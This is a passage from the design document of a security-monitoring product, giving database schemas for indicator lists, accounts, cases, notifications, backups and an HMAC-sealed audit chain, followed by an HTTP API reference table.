Migration 042 took out the accounts of one session that earlier versions had noted, but for those that somebody spoke of and those of a host that no log of Windows came from. Going down from migration 020 drops the table with everything that was said. The rows of the audit log stay.

### 8.12 Threat indicators (S27, migration 021)

```sql
CREATE TABLE indicator_lists (
  tenant_id uuid NOT NULL, id uuid PRIMARY KEY, name text NOT NULL,  -- one of each name
  origin text, terms text, enabled boolean NOT NULL, days integer,   -- days: how long it is good
  created_by text, created_at timestamptz, brought_by text, brought_at timestamptz,
  addresses integer, domains integer, files integer,                 -- what it has
  version integer NOT NULL,            -- goes up when what it has changes
  matches bigint, last_match timestamptz,
  looked_version integer NOT NULL,     -- up to here it was looked for in what is stored
  look_state text, look_from timestamptz, look_to timestamptz, look_done timestamptz,
  look_events bigint, look_found bigint
);
CREATE TABLE indicators (
  list_id uuid NOT NULL, kind text NOT NULL, value text NOT NULL,    -- together, the primary key
  note text, link text, added_in integer NOT NULL, added_at timestamptz NOT NULL,
  expires_at timestamptz
);
```

A value is written in one way (`read-value.ts`): an address as RFC 5952 says, a network by its first address, a name in lower case and in the letters of DNS, a hash in lower case. Both tables compare it byte by byte.

- **Bringing a file.** It travels to a table of its own with `COPY`, and one transaction writes what is new, what the file says differently and, with `replace`, takes out what it does not have. What stays the same is not written. Without `apply` the transaction is undone at the end, so what it says that it would do is what it does.
- **Limits.** 100 lists, 2 million indicators in all of them and 150 MB in a file.
- **What is compared:** what is in a list that is on, whose own date has not passed, when the list was brought less than `days` ago.
- **Turning one on** makes everything in it be looked for again in what is stored, because nobody compared what arrived meanwhile. The same when one that was past its date is brought again or given more days, and when an indicator that was past a date of its own comes with another one.
- **Deleting one** takes its indicators with it. The events that had something of it still say so.

### 8.13 Accounts and sessions (S32, migration 022)

```sql
CREATE TABLE accounts (
  tenant_id uuid NOT NULL, id uuid NOT NULL,       -- together, the primary key
  username text NOT NULL,                          -- one of each, whatever its capitals
  name text NOT NULL,                              -- of the person; empty when nobody wrote it
  role text NOT NULL,                              -- viewer, analyst or admin
  origin text NOT NULL,                            -- configuration (there is one) or dashboard
  password_hash text,                              -- argon2id; null for the one of the configuration
  configuration_mark bytea,                        -- and this only for that one
  password_version integer NOT NULL,               -- goes up with each password
  temporary_until timestamptz,                     -- null once the person chose theirs
  second_factor bytea, second_factor_step bigint,  -- the sealed secret and the last code used
  code_failures integer NOT NULL, code_locked_until timestamptz,
  created_at timestamptz NOT NULL, created_by text, last_sign_in_at timestamptz,
  disabled_at timestamptz, disabled_by text
);
CREATE TABLE account_recovery_codes (tenant_id uuid, account_id uuid, code_hash bytea);
CREATE TABLE sessions (
  id_hash bytea PRIMARY KEY,                       -- HMAC-SHA256 of the token of the cookie
  tenant_id uuid NOT NULL, account_id uuid NOT NULL,
  password_version integer NOT NULL,               -- of the password that was checked
  created_at timestamptz, last_seen_at timestamptz, expires_at timestamptz, ip inet, user_agent text
);
```

- **Reading a session reads its account.** It is good only while the account is not disabled and has the password that was checked, and it brings the role as it is now. So another role, another password or a closed account take effect with the next request.
- **The account of the configuration** gets its row when the server starts. `configuration_mark` is an HMAC of `ADMIN_PASSWORD_HASH`: with another one, `password_version` goes up and its sessions end. The database does not let it be disabled, or be anything but an administrator.
- **A recovery code** is a row with the SHA-256 of the code and its account. Using it deletes the row.
- **An account is never deleted,** since the audit log names it.

### 8.14 Cases (S33, migration 023)

```sql
CREATE TABLE cases (
  tenant_id uuid NOT NULL, id uuid NOT NULL,       -- together, the primary key
  number integer NOT NULL,                         -- 1, 2, 3… in each organization
  title text NOT NULL,
  owner_id uuid,                                   -- of an account; null when nobody has it
  opened_at timestamptz NOT NULL, opened_by text NOT NULL,
  closed_at timestamptz, closed_by text,           -- these four together, or none of them
  resolution text, summary text,                   -- also mistake, without alerts (S54, 033)
  updated_at timestamptz NOT NULL
);
CREATE TABLE case_alerts (
  tenant_id uuid NOT NULL, alert_id uuid NOT NULL, -- the primary key: one case for each alert
  case_id uuid NOT NULL, added_at timestamptz NOT NULL, added_by text NOT NULL
);
CREATE TABLE case_entries (
  tenant_id uuid NOT NULL, id uuid NOT NULL, case_id uuid NOT NULL,
  seq bigint GENERATED ALWAYS AS IDENTITY,         -- the order in which they were written
  at timestamptz NOT NULL, made_by text NOT NULL, action jsonb NOT NULL
);
```

- **How many alerts it has, the highest of them and when the first was raised** are asked to its alerts on each read. They are right whatever somebody did to one of them meanwhile.
- **A change locks the row of its case** and is one transaction with its entry, what it does to the alerts and its row in the audit log. Two people who change the same case go one after the other, and the second one finds it as the first one left it.
- **The next number** is taken under a lock of its own, so two cases that are opened at once are two numbers, with none missing between them.
- **An entry that a newer version wrote** is shown with who and when, without saying what it was, instead of failing the page.

### 8.15 Notifications (S34, migration 024)

```sql
CREATE TABLE destinations (
  tenant_id uuid NOT NULL, id uuid NOT NULL,       -- together, the primary key
  kind text NOT NULL,                              -- email, slack, teams, telegram or webhook
  name text NOT NULL,                              -- unique, whatever its capitals
  settings jsonb NOT NULL, credentials bytea NOT NULL,
  host text NOT NULL,                              -- of the address, which is a secret
  language text NOT NULL, rules jsonb NOT NULL, dashboard_url text,
  enabled boolean NOT NULL,
  summary_day date,                                -- the last one whose summary was made
  last_sent_at timestamptz,
  worked_at timestamptz,                           -- what it has works (S54, migration 033)
  failing_since timestamptz, failures integer NOT NULL,
  error_code text, error_status integer, error_at timestamptz,
  next_attempt_at timestamptz,                     -- nobody sends to it before this
  created_at timestamptz NOT NULL, updated_at timestamptz NOT NULL
);
CREATE TABLE notices (                             -- what a destination has to be told
  tenant_id uuid NOT NULL, destination_id uuid NOT NULL,
  subject_id uuid NOT NULL,                        -- the three, the primary key: nothing twice
  subject text NOT NULL,                           -- alert or case
  held boolean NOT NULL,                           -- until the working hours begin
  created_at timestamptz NOT NULL
);
CREATE TABLE messages (                            -- what goes out, made of the notices
  tenant_id uuid NOT NULL, id uuid NOT NULL, destination_id uuid NOT NULL,
  seq bigint GENERATED ALWAYS AS IDENTITY,         -- the order in which they go out
  content jsonb NOT NULL, refusals integer NOT NULL,
  created_at timestamptz NOT NULL, sent_at timestamptz
);
```

- **What can be used to send**, an address, a password or a token, and the key that signs a webhook, is sealed with AES-256-GCM under a key derived from `SESSION_SECRET` and bound to its row. No answer of the API, no log line and no row of the audit log has it. With another `SESSION_SECRET` it cannot be read, the page says so, and somebody writes it again.
- **A message that went out** is forgotten after 30 days. One that did not is kept until it goes out, or until its destination is turned off or deleted.
- **A destination that a newer version wrote** and this one cannot read is told nothing, and the page says how many there are.

### 8.16 Tasks and actions (S36, migration 025)

```sql
CREATE TABLE case_tasks (
  tenant_id uuid NOT NULL, id uuid NOT NULL, case_id uuid NOT NULL,
  seq bigint GENERATED ALWAYS AS IDENTITY,         -- the order in which they were added
  text text NOT NULL,
  guide_rule text, guide_title text,               -- these four together, or none of them:
  guide_part text, guide_index integer,            -- a step of a guide, once in each case
  state text NOT NULL,                             -- open, done or skipped
  added_at timestamptz NOT NULL, added_by text NOT NULL,
  ended_at timestamptz, ended_by text, note text
);
CREATE TABLE actions (
  tenant_id uuid NOT NULL, id uuid NOT NULL,
  name text NOT NULL,                              -- unique, whatever its capitals
  description text NOT NULL, target text NOT NULL, -- host, user or address
  approvers text NOT NULL,                         -- other or anyone
  credentials bytea NOT NULL, host text NOT NULL,  -- the address and the key, sealed
  enabled boolean NOT NULL,
  version integer NOT NULL,                        -- another one after each change
  created_at timestamptz NOT NULL, updated_at timestamptz NOT NULL
);
CREATE TABLE action_runs (                         -- each time that somebody asked for one
  tenant_id uuid NOT NULL, id uuid NOT NULL, case_id uuid NOT NULL,
  seq bigint GENERATED ALWAYS AS IDENTITY,
  action_id uuid, action_version integer NOT NULL, -- null when the action was deleted
  action jsonb NOT NULL,                           -- what it said when it was asked for
  target_kind text NOT NULL, target text NOT NULL, reason text NOT NULL,
  state text NOT NULL,                             -- waiting, sending, done, failed, rejected
                                                   -- or expired
  asked_at timestamptz NOT NULL, asked_by text NOT NULL, asked_by_id uuid NOT NULL,
  expires_at timestamptz NOT NULL,
  decided_at timestamptz, decided_by text, note text,
  body text,                                       -- what is sent, written with the approval
  attempts integer NOT NULL, next_attempt_at timestamptz,
  error_code text, error_status integer, error_at timestamptz,
  ended_at timestamptz,
  CHECK (state NOT IN ('sending', 'done', 'failed')
         OR (decided_at IS NOT NULL AND decided_by IS NOT NULL AND body IS NOT NULL))
);
```

- **The address of an action and its key** are sealed as those of the notifications (§8.15), under a key of their own.
- **Who changes a run locks its case first**, whoever approves it and the responder too, so two of them never wait for each other, and one request has one answer.
- **While something is being sent** its `next_attempt_at` is a minute ahead: no other process sends it, and if this one stops, it is sent again after that.

### 8.17 How the server is (S46, migration 026)

```sql
CREATE TABLE health_samples (
  at timestamptz PRIMARY KEY,
  events integer NOT NULL, rejected integer NOT NULL, refused integer NOT NULL,
  busy_ms integer NOT NULL, evaluated integer NOT NULL, rules_ms integer NOT NULL,
  longest_wait_ms integer,
  waiting integer NOT NULL, held_alerts integer NOT NULL,
  database_bytes bigint NOT NULL, disk_free bigint, disk_total bigint, memory_bytes bigint NOT NULL,
  signs text[] NOT NULL DEFAULT '{}',
  CHECK (num_nonnulls(disk_free, disk_total) IN (0, 2))
);
CREATE INDEX health_samples_signs_idx ON health_samples (at) WHERE signs <> '{}';
```

- **One row each minute**, for 35 days: about 50,000 rows and 10 MB. It is of the installation and not of an organization, so it has no tenant.
- **Without a row the server was off**, or its database was. What was counted meanwhile goes in the next one.
- **`signs`** are the codes of §7.7 that the monitors look at: `records_changed`, `disk_low`, `ingest_busy`, `copies_failing`, `lines_unread|<source>|<host>` and `hosts_late|<source>|<host>`, 100 at most. One began at the first row that has it after an hour without it.

### 8.18 The copies of the database (S45, migration 027)

`deploy/backup.sh` takes them, in a container of its own with the programs of PostgreSQL, and not the server: a copy has to be readable without Ámbar, and has to be taken when Ámbar does not work. What the page of Health says of them comes from one table, where the script itself writes each one that it tried.

```sql
CREATE TABLE backups (
  name text PRIMARY KEY,             -- of its folder: 20261225T080000Z
  folder text NOT NULL,              -- where the copies are
  started_at timestamptz NOT NULL, finished_at timestamptz NOT NULL,
  problem text,                      -- folder, moved, dump, damaged or trial; null when it is good
  bytes bigint NOT NULL,             -- what all of them take
  events bigint NOT NULL,
  days integer NOT NULL,             -- days of events that it has
  tried_days integer NOT NULL        -- and how many were brought back to try it
);
```

- **All of a copy is of the same moment.** One transaction holds a snapshot, and each `pg_dump` and each count reads with it, whatever arrives meanwhile. Each program lets go of its tables when it ends, so a day of events can leave while the others are being read.
- **A day of events is a file, and the copies share it.** `database.dump` has everything but the rows of `events`, and each of its tables (§8.5) goes to `events/events_20261224.<key>.dump`. The key is a hash of how many rows it has, of the sum of the transactions that wrote them (`xmin`) and of the last migration. The number of a transaction only grows, so with as many rows the sum is the same only if none is another one. A day that did not change is there already and is not read again but for that sum.
- **A copy is good when it came back.** The script makes a PostgreSQL in a volume of its own, without network, and puts in it the tables, the rows and then the indexes, as it does when the copy is needed: it is the same code. Every table has to have the rows that it had. Of the events go the days that nobody brought back yet, which are the ones that this copy wrote, and one of the others, which is another one each night. As many go as fit in the disk, by what each table takes (`sizes.tsv`), and the rest wait in `events/untried` for the nights after (S58). The rest are compared with their SHA-256, and so is every other file.
- **Nothing has its name before it is whole.** A copy is written in `.partial` and renamed at the end. One that is not good stays with the reason in its name (`20261225T080000Z-trial`), and nobody brings it back by mistake.
- **An empty folder is not the one of the copies,** as with the archive (§8.8): when the last good one that was written in that folder is not in it, and no other copy is, the script says so and writes nothing. With other copies there it goes on, and its log says which one is missing: a database that was brought back knows only of the copies of before. With another disk in the place of one that broke, a folder with another name in `BACKUP_DIR` begins again.
- **A file that changed by itself** (`damaged`) is put aside, and the next copy writes that day again if the database still has it.
- **What stays:** the last one of each day for `BACKUP_KEEP_DAYS` days, those of today, and the last good one always. A file of events goes when no copy has it.
- **One at a time,** the one of the night or the one that somebody asks for: an advisory lock of the database keeps the turn.
- **`deploy/ambar`** takes one before it starts a version whose migrations the database does not have, and brings one back with its settings, its authority and its certificates, in the same machine or in another.

### 8.19 The chain of what was done (S41, migration 028)

The application never changes a row of `audit_log` or of `case_entries` (§8.14). Whoever has the password of the database can, and nothing would show it. So each row has a link, with a seal that only the server can make (`packages/server/src/records/`, [decisions/S41.md](decisions/S41.md)).

```sql
CREATE TABLE record_links (
  tenant_id uuid NOT NULL,
  link bigint NOT NULL,              -- 1, 2, 3 ... without a gap
  kind text NOT NULL,                -- audit or case
  row_id uuid NOT NULL,              -- without a foreign key: what is gone has to be seen
  linked_at timestamptz(3) NOT NULL,
  seal bytea NOT NULL,               -- 32 bytes
  PRIMARY KEY (tenant_id, link), UNIQUE (tenant_id, kind, row_id)
);
```

- **The seal** is an HMAC-SHA256 of the seal before it, the number of the link, its time and what the row says, with a key that HKDF derives from `SESSION_SECRET`. What a row says is the text that PostgreSQL makes of all its columns, the same when it is sealed and when it is checked, so nothing depends on how a value was written.
- **With the change, or not at all.** The row, its link and the change that it is about are of one transaction. The types ask for its client, and `recordAudit` fails outside `withTransaction`. An upload is the only thing that takes several, and it is written down before the first one.
- **One after another.** Each link needs the one before it, so whoever writes one has a lock until the commit. `leaveForTheEnd` keeps that for the last moment of the transaction: nobody waits for more than a commit, and two transactions cannot wait for each other.
- **What a version without links wrote** gets them when the first link is written, in the order of its times. It is sealed as it was at that moment, and the page says since when.
- **Looking at it** goes over every link, once a day and when an administrator asks. It finds rows that say something else, rows and links that are gone, and rows without a link. The row after a link that is gone is said too: its seal was made with that link, so nobody can check it. Each minute the server also looks whether the last link that it saw is still there, because a chain cut at its end is a good chain. After each look the log of the server has the number and the seal of the last link, which is a mark outside of the database. Two hundred thousand links take two and a half seconds, a thousand at a time.
- **What was found stays there** until an administrator takes note of it with a reason. That is an entry more (`audit.accept`), with which links and rows it is about and a mark of what they said then. A note counts only while its own seal fits, and what it says of entries that are there only while they say the same: when one of them changes again, they are said again. Nothing is sealed again, so what was wrong can always be seen.
- **Another `SESSION_SECRET`** needs the one before, once, in `SESSION_SECRET_PREVIOUS`: when the server starts, what fits with the old one is sealed with the new one, and what did not fit still does not (`security/change-secrets.ts`). The same transaction seals again the second factors and the credentials of the destinations and the actions, and `CONNECTOR_SECRET_KEY_PREVIOUS` does it for the connectors.

### 8.20 Keys for programs (S41, migration 029)

```sql
CREATE TABLE api_keys (
  tenant_id uuid NOT NULL, id uuid NOT NULL,
  account_id uuid NOT NULL,          -- in whose name it asks
  name text NOT NULL,
  key_hash bytea NOT NULL UNIQUE,    -- SHA-256 of the key, which is shown once
  prefix text NOT NULL,              -- its first 12 characters, to know which one it is
  role text NOT NULL,                -- viewer or analyst
  password_version integer NOT NULL, -- the password of the account when it was made
  created_at timestamptz NOT NULL, expires_at timestamptz NOT NULL,
  last_used_at timestamptz,          -- to the minute
  revoked_at timestamptz,
  PRIMARY KEY (tenant_id, id)
);
```

A key works while it is not revoked, its days are not over, its account is not disabled and `password_version` is the one of the account. Nothing has to be written for any of the last three, so there is no moment in which it still works. Disabling an account also revokes its keys: enabling it again does not bring them back.

### 8.21 Passkeys (S40, migration 030)

```sql
CREATE TABLE passkeys (
  tenant_id uuid NOT NULL, id uuid NOT NULL,
  account_id uuid NOT NULL,
  name text NOT NULL,
  credential_id bytea NOT NULL UNIQUE, -- how the browser calls it
  public_key bytea NOT NULL,           -- SPKI
  algorithm integer NOT NULL,          -- of COSE: -7, -8 or -257
  origin text NOT NULL,                -- the only address where it works
  sign_count bigint NOT NULL,          -- how many times it said that it had signed
  synced boolean NOT NULL,             -- it can be in more devices than one
  password_version integer NOT NULL,   -- the password of the account when it was made
  created_at timestamptz NOT NULL, last_used_at timestamptz,
  PRIMARY KEY (tenant_id, id)
);
CREATE TABLE spent_challenges (hash bytea PRIMARY KEY, expires_at timestamptz NOT NULL);
```

With all of it nobody can sign in: it has only public halves. `password_version` does what it does in a session and in a key. The migration also gives each session an `id`, to end it from another one, and `signed_in_with`.

### 8.22 With whom of the provider an account opens (S40, migration 031)

```sql
CREATE TABLE account_identities (
  tenant_id uuid NOT NULL, account_id uuid NOT NULL,  -- together, the primary key: one each
  issuer text NOT NULL, subject text NOT NULL,        -- how the provider calls that person
  shown_as text NOT NULL,                             -- their address the last time
  password_version integer NOT NULL,
  created_at timestamptz NOT NULL, last_used_at timestamptz,
  UNIQUE (tenant_id, issuer, subject)                 -- and nobody opens two
);
```

### 8.23 What the events of a day add up to (S53, migration 032)

```sql
CREATE TABLE event_day_counts (
  day date PRIMARY KEY,                       -- in UTC, as the tables of the days
  id uuid NOT NULL UNIQUE,                    -- which count it is
  counted_at timestamptz NOT NULL,
  slots integer[],                            -- events in each five minutes, 288 of them
  addresses boolean NOT NULL, users boolean NOT NULL  -- whether the two lists have the day
);
CREATE TABLE event_day_addresses (day date, src_ip inet, events integer, PRIMARY KEY (day, src_ip));
CREATE TABLE event_day_users (day date, user_name text, events integer, PRIMARY KEY (day, user_name));
```

The Overview says how many events there are in each hour or day of its range, and from which addresses and of which users. For the last thirty days that was going over every event of them. But a day that ended does not change, so it is counted once, two hours after it ends, by whoever looks after the days (§8.5), ten of them in each turn. `event-totals.ts` adds up the days that are whole in a range and counted, and reads the events of the rest: of today and of part of the first day. The week that a report is about is counted in the same way. The numbers are those that reading everything would give, and a test compares them over ranges, steps and clocks chosen at random.

- **A count that is there is right.** Whoever stores events of a day before today takes its count away afterwards in the same transaction, and so does whoever removes a day or brings one back from the archive. To count a day, a row says first that it is being done and which count it is, while for a moment nobody writes in that day. Then its events are counted without stopping anybody. In the end the row gets the numbers if it is still the same one. If events came meanwhile it is not there, and the next turn counts the day again.
- **Five minutes** are the shortest step of a chart, and every clock of the world is a whole number of them away from UTC. A range that is asked for with any other offset is read from the events.
- **How many addresses there are is chosen by whoever attacks.** Of a day with more than 50,000, or with as many users, that list is not kept, and only its events are read as before.
- **It can be lost.** All of it comes from `events`. The migration leaves the tables empty, and they fill in some hours.

### 8.24 The lines that are no event (S59, migration 036)

```sql
CREATE TABLE unread_lines (
  tenant_id uuid REFERENCES tenants (id),
  stream_id uuid REFERENCES ingest_streams (id) ON DELETE CASCADE,
  reason    text,                             -- as whoever sent them was told
  lines     bigint CHECK (lines > 0),
  first_at  timestamptz, last_at timestamptz, -- when they came
  samples   jsonb,                            -- [{ "at", "text", "cut" }], the oldest first
  PRIMARY KEY (tenant_id, stream_id, reason)
);
```

No rule sees a line that is refused and no search finds it, and the one who is told is the shipper, which throws the answer away. So a way to have a line refused is a place to hide. Of what a machine sends by itself (a token, the collector or a connector), each stream has one row for each reason: how many lines were refused for it and, as they came, the first three and the last three, cut at 1,000 characters. Whoever uploads a file reads the reasons in the answer, and nothing of it is kept here.

`pipeline/unread.ts` keeps what each call lost in memory, for fifteen seconds at most, and writes all of it with one statement, which joins it to what each row had. Who asks for the lines of a host has what is in memory written first. The ingest does not wait for the database: what this one does not take is of the next time, and when the server stops it writes what is left.

- **Whoever sends chooses how many there are and what they say.** What is kept does not grow with them. A row is of a stream that exists and of one of the reasons in `packages/shared/src/refusals.ts`, and 2,000 rows wait in memory at most; past them the lines are only counted, as before.
- **One line among many.** With the ones of both ends, whoever wants one of theirs not to be seen has to send three of the same reason before it and three after, and how many there were stays.
- **As they came**, but for what PostgreSQL does not take: a null character is written `␀`, and half of a character is the one that UTF-8 puts in its place. A page shows them as text, with the characters that are not seen written out (S55).
- **Thirty days** after the last line of a reason its row leaves, with the work of each hour. The count of `ingest_streams` stays.

The page of a host has them, for every account, as every account can read the events. The alert of a host whose lines cannot be read, and the list of Health, open it. A page says each reason in the language of whoever reads: `refusalOf` gives the key of its words, and a test reads the answers in the code of the parsers, so a new one needs its words in both languages.

### 8.25 The devices that send syslog (S65, migrations 037 and 038)

```sql
CREATE TABLE devices (
  tenant_id  uuid REFERENCES tenants (id),
  name       text,                            -- the host that it is, in every event of it
  address    inet NOT NULL,                   -- the one that it sends from
  kind       text NOT NULL CHECK (kind IN ('fortigate', 'mikrotik', 'linux', 'other')),
  timezone   text NOT NULL,                   -- for the messages that do not say theirs
  created_at timestamptz, created_by text,
  PRIMARY KEY (tenant_id, name),
  UNIQUE (tenant_id, address)
);
CREATE UNIQUE INDEX devices_name_key ON devices (tenant_id, lower(name));
```

A firewall, a switch or any machine on which nothing of Ámbar's can be installed. `kind` says which parser reads what it sends: that of a FortiGate (§4.6), that of a MikroTik (§4.10, S66), that of syslog with the messages of a Linux (§4.5), or plain syslog. There are 200 at most.

Adding one also declares its host (§8.3), so its page waits for it and says when it stops sending. Taking one out leaves what it sent. A host that sent nothing goes with it, and one that did has no limit of silence any more, so that nobody is told of what somebody decided.

### 8.26 What left the server stuck (S74, migration 041)

```sql
CREATE TABLE set_aside (
  id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
  tenant_id uuid NOT NULL,
  version text NOT NULL,             -- another version tries it again
  source text NOT NULL,              -- empty when it was neither a line nor an event
  host text NOT NULL,
  length integer,                    -- a line: how long it is,
  digest text,                       --   the SHA-256 of its first 64 KB
  sample text,                       --   and its first 1,000 characters
  event_id uuid,                     -- an event, which is stored
  at timestamptz NOT NULL
);
```

A row for each time that the server was stuck (§7.9), written by the thread that looks at it. The server reads at its start the ones of its version. They are kept for 30 days.

## 9. HTTP API

JSON over HTTP, all under `/api`. Request and response schemas live in `packages/shared/src/api.ts`. Errors use `application/problem+json`: `{ "type", "title", "status", "detail", "errors"? }`. A text with a null character, or with half of another one, is a `400` wherever it comes, since PostgreSQL keeps neither. List endpoints use keyset pagination: `limit` (default 50, max 200) and an opaque `cursor` (base64url of `ts|id`); responses are `{ "items": [...], "nextCursor": string | null }`. Times are ISO 8601; `from`/`to` default to the last 24 hours. The `status` and `level` filters accept comma-separated lists (`level=high,critical`); boolean filters are `true`/`false`.

The reference has every field of every endpoint, with who can use it: [api/](api/README.md), and [openapi.json](openapi.json) for programs. `npm run api:reference` makes both from the list in `packages/shared/src/endpoints.ts` and from the schemas, and the tests hold the answers of the server against it (S47). The table below says what each one is for and what is decided about it.

| Method and path | Purpose | Main parameters | Response |
| --- | --- | --- | --- |
| `GET /api/health` | liveness and database check | — | `{ status, db, version }` |
| `GET /api/status` | how Ámbar itself is (S46, §7.7) | — | `Status`: `{ at, version, startedAt, problems, steps, ingest, detection, database, disk, copy, memory, hours, days }`; `problems` have a `code` and what each one needs to be said, with 20 hosts at most and how many more there are; `steps`, `{ host, notices, noticesAdded, retention, people }`, are the first steps that are done (S43); `notices` when something got to a destination, and `noticesAdded` when there is one (S54); `copy`, `{ at, events, bytes }`, is the last good copy of the database (S45), or null; `hours` are the last 24 in pieces of ten minutes, and `days` the size of the database at the end of each of the last 30 |
| `GET /api/metrics` | the same for Prometheus (S46, §7.7) | `Authorization: Bearer <METRICS_TOKEN>`; `401` without it, `404` when the server has none | text, version 0.0.4 of its format |
| `POST /api/ingest` | ingest lines from agents and scripts | query `source`, `host`, `tz`, `ack` (`evaluated`, the default, or `stored`; §6.2); body `text/plain` lines or `application/x-ndjson`, optionally `Content-Encoding: gzip`; `Authorization: Bearer <token>`. `403` outside the token's scope, or when the token already delivers for 1,000 source and host pairs (§8.1); `429` and `503` with `Retry-After` (below) | `IngestSummary` |
| `POST /api/collector/devices` | what the syslog collector of the installation asks (S65, §2.4) | `Authorization: Bearer <SYSLOG_TOKEN>`, `401` without it or when the server has none; body `{ refused: [{ address, lastSeenAt, docker? }], unheard? }`: who else sent something, 20 at most, and the names of the devices that it cannot listen to | `{ items: [{ name, address, kind, timezone }] }` |
| `POST /api/ingest/upload` | file upload from the dashboard, which sends a long file in pieces of whole lines (S72), and the event log of Windows and the table that Microsoft 365 exports as lines of JSON (S73) | query `source`, `host`, `tz`, `since`; body `text/plain` (≤ 5 MB). No token: requires the dashboard session and the CSRF header (S6), in every environment. Always answers with final counts. What is stored already is not stored again (§2.3) | `UploadSummary`: that of an ingest, whose `period` says from when to when the events are, with `repeated`, how many of its lines were there, and `began`, which the next pieces of the file send as `since` (S80) |
| `POST /api/ingest/recognize` | which log a file is, before it is uploaded (S72). Every parser reads up to 200 of its first lines, and nothing is stored | query `name`, the one of the file; body `text/plain` (≤ 256 KB). The same credentials as an upload | `{ source, lines, read, from }`; `source` is null when nobody reads half of them, and `from` is when the first was |
| `GET /api/events` | search events | `from`, `to`, `q` (the search language, §8.7), `source`, `host`, `user`, `ip`, `action`, `outcome`, `cursor`, `limit` | page of `NormalizedEvent` |
| `GET /api/events/histogram` | how many events a search finds, and when (S20) | the conditions of `/api/events`; `bucket`, `utcOffset` | `{ events, overTime: [{ t, count }] }`, only the times that have any |
| `GET /api/events/values` | the most frequent values of some fields among the events found (S20) | the same conditions; `fields` (1 to 12 names, with commas between), `limit` (5 by default, 50 at most) | `{ events, complete, fields: [{ field, events, different, values: [{ value, events }] }] }` |
| `GET /api/events/export` | the events found, as a file (S20) | the same conditions; `format` (`csv`, the default, or `ndjson`) | the file, newest first, 100,000 events at most |
| `GET /api/events/:id` | one event | — | `NormalizedEvent` |
| `GET /api/searches` | saved searches (S20) | — | `{ items: SavedSearch[] }`, by name |
| `POST /api/searches` | save a search (S20) | body `{ name, q }`; `400` for a search with a mistake, `409` for a name taken, whatever its case, or a search past the 200 | `201 SavedSearch` |
| `DELETE /api/searches/:id` | remove a saved search (S20) | — | `204` |
| `GET /api/alerts` | list alerts | `status`, `level`, `ruleId`, `technique`, `host`, `ip`, `user`, `from`, `to`, `sort` (`recent` by default, `severity`), `cursor`, `limit` | page of `Alert`: those that were matched between `from` and `to`, or whose last event says so (§7) |
| `GET /api/alerts/:id` | alert detail | — | `{ alert, rule: RuleMeta, monitor: MonitorMeta, events: NormalizedEvent[], why: AlertWhy, about: Entity[], countries }` (first 100 events; `rule` or `monitor` null, §7.1; `why` may be null, §5.8; `about`, who it names, §7.2). `threats`: which of its values are in a list now, §5.13. `inCase`: the case that it is in, `{ id, number, title, state }` or null, §7.3 |
| `PATCH /api/alerts/:id` | triage | body `{ status, resolution?, note? }` | `Alert` |
| `GET /api/alerts/histogram` | how many alerts a list has and when, whatever it is narrowed by (S54) | the filters of `GET /api/alerts`, `bucket`, `utcOffset` | `{ alerts, overTime }` |
| `POST /api/alerts/bulk` | bulk triage | body `{ ids: string[], status, resolution? }` | `{ updated: number }` |
| `GET /api/cases` | cases (S33, §7.3) | `state` (`open`, `closed`), `owner` (`me`, `nobody` or the id of an account), `q` (words of the title, or its number), `cursor`, `limit` | page of `Case`, the last to be opened first |
| `POST /api/cases` | open one | body `{ title, alertIds?, ownerId? }`, 500 alerts at most; without `ownerId` it is of whoever opens it, and with null of nobody; `409` below | `201 CaseDetail` |
| `GET /api/cases/people` | who can have a case | — | `{ items: [{ id, username, name }] }` |
| `GET /api/cases/times` | how many wait, and how long those of the last 30 days took | — | `{ days, opened, closed, open, withoutOwner, toOpen, toClose }`, the last two in seconds, null with none |
| `GET /api/cases/near` | what could go with an alert, before a case is opened for it | `alert` (its id) | `{ alerts: Alert[], cases }`: the open cases with an alert that is near it, five at most |
| `GET /api/cases/loose-alerts` | the open alerts of no case, to bring some into one | `about` (part of the name of a host, a user or an address) | `{ alerts: Alert[] }`, the highest first, 50 at most |
| `GET /api/cases/:id` | one case | — | `CaseDetail`: `{ case, alerts: Alert[], entries: CaseEntry[], near: Alert[], tasks: CaseTask[], runs: ActionRun[] }`, the alerts by when they happened, the entries as they were written, the tasks as they were added and the last action that somebody asked for first |
| `PATCH /api/cases/:id` | another title, or somebody else | body `{ title?, ownerId? }`, one of them at least; `409` below | `CaseDetail` |
| `POST /api/cases/:id/alerts` | bring alerts into it | body `{ alertIds }`; `409` below. Those that are in it already are left as they are | `CaseDetail` |
| `POST /api/cases/:id/alerts/remove` | take alerts out | body `{ alertIds }`; `409` below | `CaseDetail` |
| `POST /api/cases/:id/comments` | write what was found or done, also when it is closed | body `{ text }`, 4,000 characters at most | `CaseDetail` |
| `POST /api/cases/:id/close` | close it with its alerts | body `{ resolution, summary, seen? }`; `409` below, for `mistake` when it has alerts, and when somebody else did something in it after the entry `seen` | `CaseDetail` |
| `POST /api/cases/:id/reopen` | open it again | `409` below | `CaseDetail` |
| `GET /api/cases/:id/summary` | what an AI would be told of it (S37, §7.8) | `lang`; `written` (`true`), also what people wrote; `404` where nobody said with which service | `{ writer: { host, model, inside }, instructions, facts, labels, sha256 }` |
| `POST /api/cases/:id/summary` | have it write a summary, which stays in the case; not for keys | body `{ lang, written, sha256 }`, of what was seen; `409` below; `429` past 20 an hour; `502` with the code in `path` | `CaseDetail` |
| `GET /api/cases/:id/guides` | what the guides of its rules say to do (S36, §7.6), the highest rule first | `lang` | `{ items: { ruleId, title, level, steps: { part, index, text, added }[] }[] }`; `part` is `triage` or `response`; `added` when it is a task of the case already |
| `POST /api/cases/:id/tasks` | something to do | body `{ text }`, or `{ steps: { ruleId, part, index }[], lang }`, 50 at most and of the guides of the case; `409` below | `CaseDetail` |
| `PATCH /api/cases/:id/tasks/:taskId` | say that it is done or not needed, or open it again | body `{ state, note? }`, with `open`, `done` or `skipped`; `409` below | `CaseDetail` |
| `POST /api/cases/:id/runs` | ask for an action, which sends nothing | body `{ actionId, target, reason }`; an address has to be one, and no range; `409` below | `CaseDetail` |
| `POST /api/cases/:id/runs/:runId/approve` | approve it, and then it is sent | `409` below | `CaseDetail` |
| `POST /api/cases/:id/runs/:runId/reject` | say no, also whoever asked for it | body `{ note? }`; `409` below | `CaseDetail` |
| `GET /api/cases/:id/report` | the report of a case (S35, §7.5), as it is now | `lang` (`en`, the default, or `es`), of what explains each rule | `CaseReport`: `{ at, case, alerts, entries, detections, moreRules, involved, evidence }`; `evidence` is `{ events, bytes, sha256, missing }`, of the file below |
